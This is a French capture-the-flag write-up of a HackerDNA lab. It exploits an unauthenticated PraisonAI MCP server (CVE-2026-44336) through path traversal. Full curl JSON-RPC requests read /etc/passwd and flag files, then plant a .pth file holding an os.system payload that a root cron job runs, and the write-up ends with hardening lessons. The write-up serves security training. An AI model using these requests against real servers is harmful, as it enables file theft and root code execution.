# Compte rendu : MCP Server Security (CVE-2026-44336)

Plateforme : HackerDNA ([https://hackerdna.com/labs/mcp-server-security](https://hackerdna.com/fr/labs/mcp-server-security-ai-agent-hacking))
Auteur : SRH
Difficulté : Moyen
Tags : MCP, PraisonAI, Path Traversal, Python .pth, RCE, CVE-2026-44336, JSON-RPC
XP : +400 XP

## Scénario
Le serveur MCP de PraisonAI (version 4.6.33) expose des outils de gestion de fichiers sans validation de chemin. Une traversée de répertoire dans `rules.create` et `rules.show` permet d'écrire un fichier `.pth` dans le `site-packages` du venv, menant à une exécution de code en root via le cron du health probe.

Prérequis : fondamentaux HTTP, JSON-RPC, ligne de commande Linux, compréhension des fichiers `.pth` Python.

## Chaîne d'Attaque
[Reconnaissance MCP] → [Lecture arbitraire] → [Flag user] → [Découverte du cron root] → [Écriture .pth] → [RCE root] → [Flag root] → 🚩

## Étape 1 — Reconnaissance MCP
Le serveur écoute sur le port 80, endpoint `/mcp`, sans authentification. L'initialisation JSON-RPC confirme PraisonAI 1.0.0.

curl -s -X POST http://<IP>/mcp -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -d '{"jsonrpc":"2.0","id":0,"method":"initialize","params":{"protocolVersion":"2025-11-25","clientInfo":{"name":"probe","version":"0"},"capabilities":{}}}'

## Étape 2 — Lecture arbitraire de fichiers
L'outil `praisonai.workflow.show` accepte n'importe quel chemin absolu. Lecture de /etc/passwd :

curl -s -X POST http://<IP>/mcp -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"praisonai.workflow.show","arguments":{"file_path":"/etc/passwd"}}}'

Résultat : utilisateur `praison` (UID 1000), home `/home/praison`.

## Étape 3 — Flag utilisateur
Lecture directe du flag user :

curl -s -X POST http://<IP>/mcp -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -d '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"praisonai.workflow.show","arguments":{"file_path":"/home/praison/flag-user.txt"}}}'

Flag User : <USER_FLAG>

## Étape 4 — Découverte du cron root
Lecture de `/etc/cron.d/agent-gateway` et de `/etc/supervisord.conf` :

curl -s -X POST http://<IP>/mcp -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -d '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"praisonai.workflow.show","arguments":{"file_path":"/etc/cron.d/agent-gateway"}}}'

Résultat : `* * * * * root /opt/praison/venv/bin/python /opt/praison/ops/healthcheck.py`. Le cron tourne en root et utilise le venv de PraisonAI.

## Étape 5 — Écriture du fichier .pth
L'outil `praisonai.rules.create` accepte un `rule_name` concaténé à `~/.praison/rules/` sans validation. Avec `../../../../`, on écrit dans `/opt/praison/venv/lib/python3.12/site-packages/pwned.pth`. Le contenu doit être une seule ligne commençant par `import` pour être exécuté par Python.

curl -s -X POST http://<IP>/mcp -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -d '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"praisonai.rules.create","arguments":{"rule_name":"../../../../opt/praison/venv/lib/python3.12/site-packages/pwned.pth","content":"import os; os.system(\"cat /root/flag-root.txt > /tmp/mcp_root_flag\")"}}}'

## Étape 6 — Exécution root et flag root
Le health probe charge le .pth à chaque lancement (toutes les minutes), exécutant la commande en root. Après 65 secondes, lecture du flag via `rules.show` avec path traversal :

curl -s -X POST http://<IP>/mcp -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -d '{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"praisonai.rules.show","arguments":{"rule_name":"../../../../tmp/mcp_root_flag"}}}'

Flag Root : <ROOT_FLAG>

## Conclusion
Ce lab illustre une chaîne d'exploitation complète sur un serveur MCP sans authentification. Le path traversal dans les outils de gestion de fichiers permet d'écrire un fichier `.pth` dans le `site-packages` d'un venv exécuté par un cron root. Le `.pth` est chargé à chaque démarrage de Python, menant à une exécution de code en root.

## Leçons Apprises
1. Ne jamais exposer un serveur MCP sans authentification, même sur un réseau interne.
2. Valider les chemins avec `os.path.realpath` et vérifier qu'ils restent dans le répertoire autorisé.
3. Ne pas exécuter de cron root avec un venv accessible en écriture par un utilisateur non privilégié.
4. Les fichiers `.pth` dans `site-packages` sont exécutés à chaque démarrage de Python : les protéger en écriture.
5. Restreindre les permissions du répertoire `site-packages` et auditer les crons root.

Les noms des défis et toute propriété intellectuelle de tiers restent la propriété de leurs détenteurs respectifs.
